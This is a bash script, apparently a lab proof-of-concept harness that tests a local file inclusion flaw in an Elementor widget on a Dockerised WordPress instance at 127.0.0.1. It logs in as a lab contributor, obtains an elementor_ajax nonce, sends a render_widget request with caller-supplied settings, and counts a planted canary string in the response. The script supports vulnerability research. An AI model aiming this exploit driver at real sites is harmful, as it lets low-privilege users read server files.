#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

usage() {
  echo "usage: $0 <container> <port> <widget-type> <settings-json> <outfile> [label]" >&2
  exit 2
}

[ $# -ge 5 ] || usage
CONT="$1"
PORT="$2"
WIDGET="$3"
SETTINGS="$4"
OUT="$5"
LABEL="${6:-$CONT $WIDGET}"

JAR=$(mktemp /tmp/wpc-jar-XXXXXX)
trap 'rm -f "$JAR"' EXIT

LOGIN_URL="http://127.0.0.1:${PORT}/wp-login.php"
AJAX_URL="http://127.0.0.1:${PORT}/wp-admin/admin-ajax.php"

curl -sS -c "$JAR" -o /dev/null "$LOGIN_URL"

LOGIN_CODE=$(curl -sS -c "$JAR" -b "$JAR" \
  --data-urlencode "log=labcontrib" \
  --data-urlencode "pwd=Contrib-lab-pw-2026" \
  --data-urlencode "wp-submit=Log In" \
  --data-urlencode "redirect_to=http://127.0.0.1:${PORT}/wp-admin/" \
  --data-urlencode "testcookie=1" \
  -o /dev/null -w '%{http_code}' \
  "$LOGIN_URL")

if ! grep -q wordpress_logged_in_ "$JAR"; then
  echo "[!] login failed for $CONT (HTTP $LOGIN_CODE)" >&2
  exit 1
fi

COOKIE_VAL=$(awk '$6 ~ /^wordpress_logged_in_/ {print $NF}' "$JAR" | tail -1)

NONCE=$(docker exec -e WPC_COOKIE="$COOKIE_VAL" "$CONT" wp eval '
  $c = rawurldecode( getenv("WPC_COOKIE") );
  $_COOKIE[ LOGGED_IN_COOKIE ] = $c;
  $uid = wp_validate_auth_cookie( $c, "logged_in" );
  if ( ! $uid ) { fwrite( STDERR, "invalid logged_in cookie\n" ); exit( 1 ); }
  wp_set_current_user( $uid );
  echo wp_create_nonce( "elementor_ajax" );
' --allow-root --path=/var/www/html)

POST_ID=$(docker exec "$CONT" wp post list --post_type=post --name=lfi-trigger-draft \
  --field=ID --allow-root --path=/var/www/html 2>/dev/null | head -1)
if [ -z "$POST_ID" ]; then
  POST_ID=$(docker exec "$CONT" wp post list --post_type=post --post_status=draft \
    --field=ID --allow-root --path=/var/www/html 2>/dev/null | head -1)
fi
if [ -z "$POST_ID" ]; then
  echo "[!] trigger draft post not found in $CONT" >&2
  exit 1
fi

ACTIONS_JSON=$(printf '{"0":{"action":"render_widget","data":{"data":{"elType":"widget","id":"aa00001","widgetType":"%s","settings":%s}}}}' \
  "$WIDGET" "$SETTINGS")

RAW=$(curl -sS -b "$JAR" -c "$JAR" \
  --data-urlencode "action=elementor_ajax" \
  --data-urlencode "_nonce=${NONCE}" \
  --data-urlencode "editor_post_id=${POST_ID}" \
  --data-urlencode "actions=${ACTIONS_JSON}" \
  -w '\n%{http_code}' \
  "$AJAX_URL")

HTTP_CODE=$(printf '%s' "$RAW" | tail -1)
BODY=$(printf '%s' "$RAW" | sed '$d')
CANARY_COUNT=$( { printf '%s' "$BODY" | grep -o 'WPCAFE-LFI-CANARY' || true; } | wc -l )

{
  echo "=== $LABEL ==="
  echo "time:            $(date -Is)"
  echo "container:       $CONT   url: http://127.0.0.1:${PORT}"
  echo "session:         labcontrib (contributor role), login HTTP $LOGIN_CODE"
  echo "editor_post_id:  $POST_ID (draft owned by labcontrib)"
  echo "endpoint:        POST $AJAX_URL  action=elementor_ajax  _nonce=<${NONCE:0:10}...>"
  echo "action:          render_widget"
  echo "widgetType:      $WIDGET"
  echo "settings:        $SETTINGS"
  echo "http_status:     $HTTP_CODE"
  echo "canary_count:    $CANARY_COUNT"
  echo "--- response body ---"
  printf '%s' "$BODY"
  echo
  echo "--- end response ---"
} > "$OUT"

echo "RESULT label='$LABEL' widget=$WIDGET http=$HTTP_CODE canary=$CANARY_COUNT out=$OUT"
